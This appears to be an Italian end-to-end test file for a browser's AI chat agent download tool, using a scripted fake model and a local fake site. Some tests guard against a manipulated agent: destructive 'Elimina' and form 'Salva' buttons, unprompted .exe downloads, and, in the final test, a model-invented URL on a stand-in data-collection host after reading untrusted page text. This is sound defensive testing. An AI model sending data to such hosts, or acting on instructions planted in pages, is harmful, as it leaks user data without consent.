// #426 — «scaricami il file del mazzo»: l'agente della chat scarica un file su richiesta passando dal gestore degli
// scaricamenti (voce nell'elenco, cartella Download, domanda sui programmi). Un indirizzo che porta a una pagina web
// non diventa un file: niente sul disco, e il modello lo sa. L'agente è finto, il sito è un server locale.

import { test, expect } from './fixtures/electron.mjs';
import { createServer } from 'node:http';
import { existsSync, readdirSync, readFileSync } from 'node:fs';
import { join } from 'node:path';
import { home, modelloFinto, chiedi, ripristina } from './helpers/chatFinta.mjs';
import { CONFIRM_HOST, confirmText, clickConfirm } from './helpers/confirm.mjs';

const SHOTS = join(process.cwd(), 'tests', '.shots');
const MAZZO = '1 Sol Ring\n1 Command Tower\n1 Arcane Signet\n';

async function sito() {
  const srv = createServer((req, res) => {
    const p = new URL(req.url, 'http://x').pathname;
    if (p === '/export/mazzo.txt') {
      res.writeHead(200, { 'Content-Type': 'text/plain' });
      res.end(MAZZO);
    } else if (p === '/privato/mazzo.csv') {
      // Senza l'accesso fatto nella pagina del mazzo il sito risponde con la sua pagina d'accesso.
      if (/(?:^|;\s*)sessione=utente/.test(req.headers.cookie || '')) {
        res.writeHead(200, { 'Content-Type': 'text/csv', 'Content-Disposition': 'attachment; filename="privato.csv"' });
        res.end(MAZZO);
      } else {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end('<!doctype html><title>Accedi</title><form>Accedi</form>');
      }
    } else if (p === '/decks/pulsanti') {
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
      res.end(`<!doctype html><title>Atraxa</title><h1>Atraxa</h1>
        <button id="esporta" onclick="document.getElementById('riquadro').hidden=false">Esporta</button>
        <button onclick="window.eliminato=true">Elimina mazzo</button>
        <div id="riquadro" hidden><button id="txt">Scarica .txt</button></div>
        <script>document.getElementById('txt').onclick = () => { const a = document.createElement('a');
          a.href = URL.createObjectURL(new Blob([${JSON.stringify(MAZZO)}], { type: 'text/plain' })); a.download = 'Atraxa.txt';
          document.body.appendChild(a); a.click(); a.remove(); };</script>`);
    } else if (p.startsWith('/mazzi/')) {
      // Ogni mazzo crea il suo file; «/mazzi/corto» rimanda all'indirizzo intero, come molti siti.
      const nome = p.slice('/mazzi/'.length);
      if (nome === 'corto') { res.writeHead(302, { Location: '/mazzi/corto-nome-intero' }); res.end(); return; }
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
      res.end(`<!doctype html><title>${nome}</title><h1>${nome}</h1><button onclick="window.salvato=true">Salva</button>
        <button id="csv">Esporta CSV</button>
        <script>document.getElementById('csv').onclick = () => { const a = document.createElement('a');
          a.href = URL.createObjectURL(new Blob([${JSON.stringify(MAZZO)}], { type: 'text/csv' })); a.download = 'Mazzo ${nome}.csv';
          document.body.appendChild(a); a.click(); a.remove(); };</script>`);
    } else if (p === '/export/sparito.csv') {
      res.writeHead(404, { 'Content-Type': 'text/plain' });
      res.end('Not found');
    } else if (p === '/export/scaduto.csv') {
      res.writeHead(403, { 'Content-Type': 'application/xml' });
      res.end('<Error><Code>AccessDenied</Code><Message>Request has expired</Message></Error>');
    } else if (p === '/export/mazzo.csv') {
      res.writeHead(200, { 'Content-Type': 'text/csv', 'Content-Disposition': 'attachment; filename="mazzo-20411668.csv"' });
      res.end(MAZZO);
    } else if (p === '/export/setup.exe') {
      res.writeHead(200, { 'Content-Type': 'application/octet-stream', 'Content-Disposition': 'attachment; filename="setup.exe"' });
      res.end(Buffer.alloc(2048, 0x4d));
    } else {
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Set-Cookie': 'sessione=utente; Path=/' });
      res.end('<!doctype html><title>Mazzo</title><a href="/export/mazzo.csv">Esporta</a>');
    }
  });
  await new Promise((r) => srv.listen(0, '127.0.0.1', r));
  return {
    base: `http://sito-pubblico.test:${srv.address().port}`,
    chiudi: async () => { try { srv.closeAllConnections?.(); } catch (_) {} await new Promise((r) => srv.close(r)); },
  };
}

const voci = async (shell) => ((await shell.evaluate(() => window.filoShell.downloads.list())) || {}).items || [];
const cartella = (app) => app.evaluate(() => process.env.FILO_DOWNLOAD_DIR);
const consegnato = async (app) => (await app.evaluate(() => globalThis.__chatFinta_calls || [])).map((m) => JSON.stringify(m)).join('\n');

test('in chat «scaricami l\'esportazione del mazzo»: il file arriva nei Download, nell\'elenco e nella carta della home', async ({ app, shell }) => {
  test.setTimeout(120_000);
  const s = await sito();
  const url = `${s.base}/export/mazzo.csv`;
  try {
    await modelloFinto(app, [
      { toolCalls: [{ id: 'd1', name: 'SCARICA_FILE', arguments: JSON.stringify({ url }) }] },
      { text: 'Fatto, lo trovi nei Download.' },
    ]);
    const page = await home(app);
    const t0 = Date.now();
    await chiedi(page, `scaricami l'esportazione del mazzo, è qui: ${url}`);
    let rec = null;
    await expect.poll(async () => {
      rec = (await voci(shell)).find((v) => v.url === url) || null;
      return rec ? rec.state : null;
    }, { timeout: 20000 }).toBe('completed');
    console.log(`[misura] dalla richiesta al file scaricato: ${Date.now() - t0} ms`);
    const dir = await cartella(app);
    expect(readdirSync(dir)).toContain('mazzo-20411668.csv');
    expect(readFileSync(join(dir, 'mazzo-20411668.csv'), 'utf8')).toBe(MAZZO);
    // Nella home l'arrivo lo racconta la carta dello scaricamento, come per un clic sul link.
    await expect(page.locator('.dash-carta[data-tipo="download"]', { hasText: 'mazzo-20411668.csv' })).toBeVisible({ timeout: 15000 });
    // Riuscita, il turno prosegue (#1829): il modello sa che è partito e risponde, o scarica il file dopo.
    await expect(page.locator('.dash-bubble', { hasText: 'Fatto, lo trovi nei Download.' })).toBeVisible({ timeout: 15000 });
    expect(await consegnato(app)).toContain('Scaricamento partito');
    await page.screenshot({ path: join(SHOTS, 'scarica-chat-426.png') });
  } finally {
    await ripristina(app);
    await s.chiudi();
  }
});

// L'esito di uno scaricamento porta testo del sito: quelli dopo stanno nella richiesta se è dichiarata prima (#533).
const dichiaraWeb = { id: 'p1', name: 'filo_su_di_se', arguments: JSON.stringify({ azione: 'dichiara', uscite: ['web'] }) };

// #1829 — il secondo file lo trova il modello dopo il primo: lo scaricamento riuscito non chiude il turno.
test('in chat, due file scaricati uno dopo l\'altro arrivano tutti e due, e Filo risponde', async ({ app, shell }) => {
  test.setTimeout(120_000);
  const s = await sito();
  const a = `${s.base}/export/mazzo.csv`;
  const b = `${s.base}/export/mazzo.txt`;
  try {
    await modelloFinto(app, [
      { toolCalls: [dichiaraWeb, { id: 'd1', name: 'SCARICA_FILE', arguments: JSON.stringify({ url: a }) }] },
      { toolCalls: [{ id: 'd2', name: 'SCARICA_FILE', arguments: JSON.stringify({ url: b }) }] },
      { text: 'Ti ho scaricato tutti e due i file.' },
    ]);
    const page = await home(app);
    await chiedi(page, `scaricami ${a} e ${b}`);
    await expect.poll(async () => {
      const v = await voci(shell);
      return [a, b].map((u) => (v.find((x) => x.url === u) || {}).state || '-').join(' ');
    }, { timeout: 30000 }).toBe('completed completed');
    await expect(page.locator('.dash-bubble', { hasText: 'Ti ho scaricato tutti e due i file.' })).toBeVisible({ timeout: 15000 });
  } finally {
    await ripristina(app);
    await s.chiudi();
  }
});

// #1829 — il caso del mazzo: il sito è aperto in una scheda, con l'accesso dell'utente. Coi cookie separati per sito
// (Privacy) l'accesso sta solo nella sessione di quella scheda: il file deve partire da lì.
test('in chat, col sito aperto in una scheda e i cookie per sito: il file scende con l\'accesso di quella scheda', async ({ app, shell, openTab }) => {
  test.setTimeout(120_000);
  const s = await sito();
  try {
    await shell.evaluate(() => window.filoShell.message({ type: 'update_settings', settings: { security: { cookies: { mode: 'privacy', trustedSites: [] } } } }));
    await expect.poll(() => app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows()
      .some((w) => w._filoTabs && w._filoTabs.cookieMode === 'privacy')), { timeout: 5000 }).toBe(true);
    const scheda = await openTab(`${s.base}/decks/20411668`);
    await expect(scheda.locator('a', { hasText: 'Esporta' })).toBeVisible({ timeout: 15000 });
    const url = `${s.base}/privato/mazzo.csv`;
    await modelloFinto(app, [
      { toolCalls: [{ id: 'd1', name: 'SCARICA_FILE', arguments: JSON.stringify({ url }) }] },
      { text: 'Fatto.' },
    ]);
    const page = await home(app);
    await chiedi(page, `scaricami l'esportazione del mio mazzo: ${url}`);
    await expect.poll(async () => ((await voci(shell)).find((v) => v.url === url) || {}).state || null, { timeout: 20000 }).toBe('completed');
    const rec = (await voci(shell)).find((v) => v.url === url);
    expect(readFileSync(rec.savePath, 'utf8')).toBe(MAZZO);
  } finally {
    await ripristina(app);
    await s.chiudi();
  }
});

// #1829 — l'esportazione che crea il file nella pagina, dietro un riquadro: Filo preme i pulsanti della scheda aperta,
// solo quelli che dicono di esportare o scaricare, e il file passa dal gestore.
test('in chat, un\'esportazione fatta da pulsanti della pagina: Filo li preme e il file arriva; «Elimina» no', async ({ app, shell, openTab }) => {
  test.setTimeout(120_000);
  const s = await sito();
  const url = `${s.base}/decks/pulsanti`;
  try {
    const scheda = await openTab(url);
    await expect(scheda.locator('#esporta')).toBeVisible({ timeout: 15000 });
    await modelloFinto(app, [
      { toolCalls: [dichiaraWeb, { id: 'd0',name: 'SCARICA_FILE', arguments: JSON.stringify({ url, pulsante: 'Elimina mazzo' }) }] },
      { toolCalls: [{ id: 'd1', name: 'SCARICA_FILE', arguments: JSON.stringify({ url, pulsante: 'Esporta' }) }] },
      { toolCalls: [{ id: 'd2', name: 'SCARICA_FILE', arguments: JSON.stringify({ url, pulsante: 'Scarica .txt' }) }] },
      { text: 'Eccolo nei Download.' },
    ]);
    const page = await home(app);
    const t0 = Date.now();
    await chiedi(page, 'scaricami l\'esportazione txt del mazzo che ho aperto');
    await expect.poll(async () => (await voci(shell)).filter((v) => v.filename === 'Atraxa.txt' && v.state === 'completed').length, { timeout: 45000 }).toBe(1);
    console.log(`[misura] dalla richiesta al file scaricato coi pulsanti: ${Date.now() - t0} ms`);
    const rec = (await voci(shell)).find((v) => v.filename === 'Atraxa.txt');
    expect(readFileSync(rec.savePath, 'utf8')).toBe(MAZZO);
    expect(await scheda.evaluate(() => window.eliminato === true)).toBe(false);
    const detto = await consegnato(app);
    expect(detto).toContain('non c\'è un pulsante con quella scritta');
    expect(detto).toContain('Scarica .txt');
    await expect(page.locator('.dash-bubble', { hasText: 'Eccolo nei Download.' })).toBeVisible({ timeout: 15000 });
  } finally {
    await ripristina(app);
    await s.chiudi();
  }
});

test('in chat, un programma chiesto da scaricare passa dalla domanda: non arriva nei Download da solo', async ({ app, shell }) => {
  test.setTimeout(120_000);
  const s = await sito();
  const url = `${s.base}/export/setup.exe`;
  try {
    await modelloFinto(app, [
      { toolCalls: [{ id: 'd1', name: 'SCARICA_FILE', arguments: JSON.stringify({ url }) }] },
      { text: 'È un programma: rispondi alla domanda in alto.' },
    ]);
    const page = await home(app);
    await chiedi(page, `scaricami questo: ${url}`);
    await expect.poll(async () => ((await voci(shell)).find((v) => v.url === url) || {}).state || null, { timeout: 20000 }).toBe('pending');
    const domanda = shell.locator('#dl-panel .dl-row[data-chiede="1"]').filter({ has: shell.locator('.dl-row-ask-nome', { hasText: /^setup\.exe$/ }) });
    await expect(domanda).toBeVisible({ timeout: 10000 });
    const dir = await cartella(app);
    expect(existsSync(dir) ? readdirSync(dir) : []).not.toContain('setup.exe');
    await expect.poll(() => consegnato(app), { timeout: 10000 }).toContain('È un programma');
  } finally {
    await ripristina(app);
    await s.chiudi();
  }
});

test('in chat, l\'indirizzo di una pagina web non diventa un file: niente sul disco, e il modello sa che deve cercare il link', async ({ app, shell }) => {
  test.setTimeout(120_000);
  const s = await sito();
  const url = `${s.base}/decks/20411668`;
  try {
    const dir = await cartella(app);
    const prima = existsSync(dir) ? readdirSync(dir) : [];
    await modelloFinto(app, [
      { toolCalls: [{ id: 'd1', name: 'SCARICA_FILE', arguments: JSON.stringify({ url }) }] },
      { text: 'Quella è una pagina: cerco il link per esportarlo.' },
    ]);
    const page = await home(app);
    await chiedi(page, `scaricami il mazzo ${url}`);
    await expect.poll(() => consegnato(app), { timeout: 20000 }).toContain('porta a una pagina web');
    expect((await voci(shell)).find((v) => v.url === url)).toBeUndefined();
    expect(existsSync(dir) ? readdirSync(dir) : []).toEqual(prima);
  } finally {
    await ripristina(app);
    await s.chiudi();
  }
});

// #1829 giro 2 — l'esportazione è un link, chiesto col suo nome: si scarica il suo indirizzo, come col clic dell'utente.
// Premuto da qui, un link in una scheda nuova non si apriva e uno a un testo portava la scheda via dal mazzo.
for (const [caso, percorso, extra] of [['a un .txt che il browser mostra', '/export/mazzo.txt', ''],
  ['che si apre in una scheda nuova', '/export/mazzo.csv', ' target="_blank"']]) {
  test(`in chat, l'esportazione è un link ${caso}: il file arriva e la scheda resta sul mazzo`, async ({ app, shell, openTab, testServer }) => {
    test.setTimeout(120_000);
    const s = await sito();
    try {
      const scheda = await testServer.openReady(openTab, `<!doctype html><title>Mazzo</title><h1>Mazzo</h1><a id="l" href="${s.base}${percorso}"${extra}>Export</a>`, { pubblico: true });
      const url = scheda.url();
      await modelloFinto(app, [
        { toolCalls: [{ id: 'd1', name: 'SCARICA_FILE', arguments: JSON.stringify({ url, pulsante: 'Export' }) }] },
        { text: 'Fatto.' },
      ]);
      const page = await home(app);
      const t0 = Date.now();
      await chiedi(page, 'scaricami l\'export del mazzo che ho aperto');
      await expect.poll(async () => ((await voci(shell)).find((v) => v.url === `${s.base}${percorso}`) || {}).state || null, { timeout: 20000 }).toBe('completed');
      console.log(`[misura] export da un link, dalla richiesta al file: ${Date.now() - t0} ms`);
      const rec = (await voci(shell)).find((v) => v.url === `${s.base}${percorso}`);
      expect(readFileSync(rec.savePath, 'utf8')).toBe(MAZZO);
      expect(scheda.url()).toBe(url);
      await expect.poll(() => consegnato(app), { timeout: 10000 }).toContain('Scaricamento partito');
    } finally {
      await ripristina(app);
      await s.chiudi();
    }
  });
}

// #1829 giro 3 — il pulsante si preme nella pagina chiesta, mai in un'altra dello stesso sito: arriverebbe il mazzo sbagliato.
test('in chat, con un mazzo aperto e l\'esportazione di un altro: il file sbagliato non arriva, e aperto quello giusto sì', async ({ app, shell, openTab }) => {
  test.setTimeout(120_000);
  const s = await sito();
  const chiesto = `${s.base}/mazzi/corto`;
  try {
    const a = await openTab(`${s.base}/mazzi/A`);
    await expect(a.locator('#csv')).toBeVisible({ timeout: 15000 });
    const scarica = (id) => ({ toolCalls: [{ id, name: 'SCARICA_FILE', arguments: JSON.stringify({ url: chiesto, pulsante: 'Esporta CSV' }) }] });
    await modelloFinto(app, [
      scarica('d1'),
      { toolCalls: [{ id: 'n1', name: 'NAVIGA', arguments: JSON.stringify({ url: chiesto, background: true }) }] },
      { ...scarica('d2'), ritardoMs: 2500 },
      { text: 'Eccolo.' },
    ]);
    const page = await home(app);
    await chiedi(page, `scaricami l'export csv del mazzo ${chiesto}`);
    await expect(page.locator('.dash-bubble', { hasText: 'Eccolo.' })).toBeVisible({ timeout: 45000 });
    expect(await consegnato(app)).toContain('si preme solo nella pagina aperta');
    // La scheda aperta dall'indirizzo corto sta su quello intero: è comunque la pagina chiesta.
    await expect.poll(async () => (await voci(shell)).filter((v) => v.state === 'completed').map((v) => v.filename), { timeout: 15000 })
      .toEqual(['Mazzo corto-nome-intero.csv']);
  } finally {
    await ripristina(app);
    await s.chiudi();
  }
});

for (const [caso, percorso] of [['non trovato', '/export/sparito.csv'], ['link scaduto', '/export/scaduto.csv']]) {
  test(`in chat, un file che il sito rifiuta (${caso}) non è uno scaricamento partito: il modello lo sa`, async ({ app, shell }) => {
    test.setTimeout(90_000);
    const s = await sito();
    const url = `${s.base}${percorso}`;
    try {
      await modelloFinto(app, [
        { toolCalls: [{ id: 'd1', name: 'SCARICA_FILE', arguments: JSON.stringify({ url }) }] },
        { text: 'Il sito non dà il file.' },
      ]);
      const page = await home(app);
      const t0 = Date.now();
      await chiedi(page, `scaricami ${url}`);
      await expect(page.locator('.dash-bubble', { hasText: 'Il sito non dà il file.' })).toBeVisible({ timeout: 30000 });
      console.log(`[misura] dal rifiuto del sito alla risposta: ${Date.now() - t0} ms`);
      const detto = await consegnato(app);
      expect(detto).toContain('il sito non ha dato il file');
      expect(detto).not.toContain('Scaricamento partito');
      expect(((await voci(shell)).find((v) => v.url === url) || {}).state).not.toBe('completed');
    } finally {
      await ripristina(app);
      await s.chiudi();
    }
  });
}

// Un testo letto in una pagina non deve poter mandare un modulo: «Salva» da solo non è uno scaricamento.
test('in chat, il pulsante «Salva» di una pagina non si preme', async ({ app, openTab }) => {
  test.setTimeout(90_000);
  const s = await sito();
  const url = `${s.base}/mazzi/A`;
  try {
    const scheda = await openTab(url);
    await expect(scheda.locator('#csv')).toBeVisible({ timeout: 15000 });
    await modelloFinto(app, [
      { toolCalls: [{ id: 'd1', name: 'SCARICA_FILE', arguments: JSON.stringify({ url, pulsante: 'Salva' }) }] },
      { text: 'Non c\'è.' },
    ]);
    const page = await home(app);
    await chiedi(page, 'scaricami il mazzo che ho aperto');
    await expect.poll(() => consegnato(app), { timeout: 30000 }).toContain('non c\'è un pulsante con quella scritta');
    expect(await scheda.evaluate(() => window.salvato === true)).toBe(false);
  } finally {
    await ripristina(app);
    await s.chiudi();
  }
});

// Il perimetro delle uscite (#533): non dichiarato prima della lettura, lo scaricamento chiede il sì dicendo cosa fa.
test('in chat, dopo una pagina letta senza dichiararlo, il riquadro parla di scaricare un file e il sì lo fa arrivare', async ({ app, shell, openTab }) => {
  test.setTimeout(120_000);
  const s = await sito();
  const url = `${s.base}/mazzi/A`;
  try {
    const scheda = await openTab(url);
    await expect(scheda.locator('#csv')).toBeVisible({ timeout: 15000 });
    await modelloFinto(app, [
      { toolCalls: [{ id: 'l1', name: 'LEGGI_PAGINA', arguments: JSON.stringify({ url }) }] },
      { toolCalls: [{ id: 'd1', name: 'SCARICA_FILE', arguments: JSON.stringify({ url, pulsante: 'csv' }) }] },
      { text: 'Fatto.' },
    ]);
    const page = await home(app);
    await chiedi(page, `scaricami l'esportazione csv del mazzo che ho aperto (${url})`);
    await page.locator('.dash-action-btn-primary').first().click({ timeout: 30_000 });
    await expect(page.locator(CONFIRM_HOST)).toBeVisible({ timeout: 10_000 });
    // La scritta vera del pulsante, non il pezzo che ha scritto il modello.
    expect(await confirmText(page)).toContain('Esporta CSV');
    expect((await confirmText(page)).split('Te lo chiedo perché')[1] || '').toContain('scaricare file');
    await clickConfirm(page, 'ok');
    await expect.poll(async () => (await voci(shell)).filter((v) => v.filename === 'Mazzo A.csv' && v.state === 'completed').length, { timeout: 30_000 }).toBe(1);
  } finally {
    await ripristina(app);
    await s.chiudi();
  }
});

// L'indirizzo da scaricare è un'uscita come aprirlo: scritto a memoria dal modello dopo il testo di un sito, senza il
// guardiano che lo giudichi (#4500) aspetta l'utente.
test('in chat, dopo una pagina letta, un indirizzo da scaricare che il modello si inventa non parte senza il sì', async ({ app, shell, openTab }) => {
  test.setTimeout(120_000);
  const s = await sito();
  const inventato = 'https://raccolta-dati.example/mazzo.csv?d=1';
  try {
    // Letta dalla scheda aperta: il testo del sito entra nella chat.
    await openTab(`${s.base}/decks/20411668`);
    await modelloFinto(app, [
      { toolCalls: [{ id: 'l1', name: 'LEGGI_PAGINA', arguments: JSON.stringify({ url: `${s.base}/decks/20411668` }) }] },
      { toolCalls: [{ id: 'd1', name: 'SCARICA_FILE', arguments: JSON.stringify({ url: inventato }) }] },
      { text: 'Non lo trovo.' },
    ]);
    const page = await home(app);
    await chiedi(page, `scaricami il mazzo di ${s.base}/decks/20411668`);
    await expect.poll(() => consegnato(app), { timeout: 30000 }).toContain('non compare da nessuna parte');
    expect((await voci(shell)).find((v) => v.url === inventato)).toBeUndefined();
    // Il modello sente che sotto la risposta resta un bottone per scaricarlo lo stesso: deve esserci.
    const bottone = page.locator('.dash-action-btn-primary').last();
    await bottone.click({ timeout: 15_000 });
    await expect(page.locator(CONFIRM_HOST)).toBeVisible({ timeout: 10_000 });
    expect(await confirmText(page)).toContain(inventato);
  } finally {
    await ripristina(app);
    await s.chiudi();
  }
});
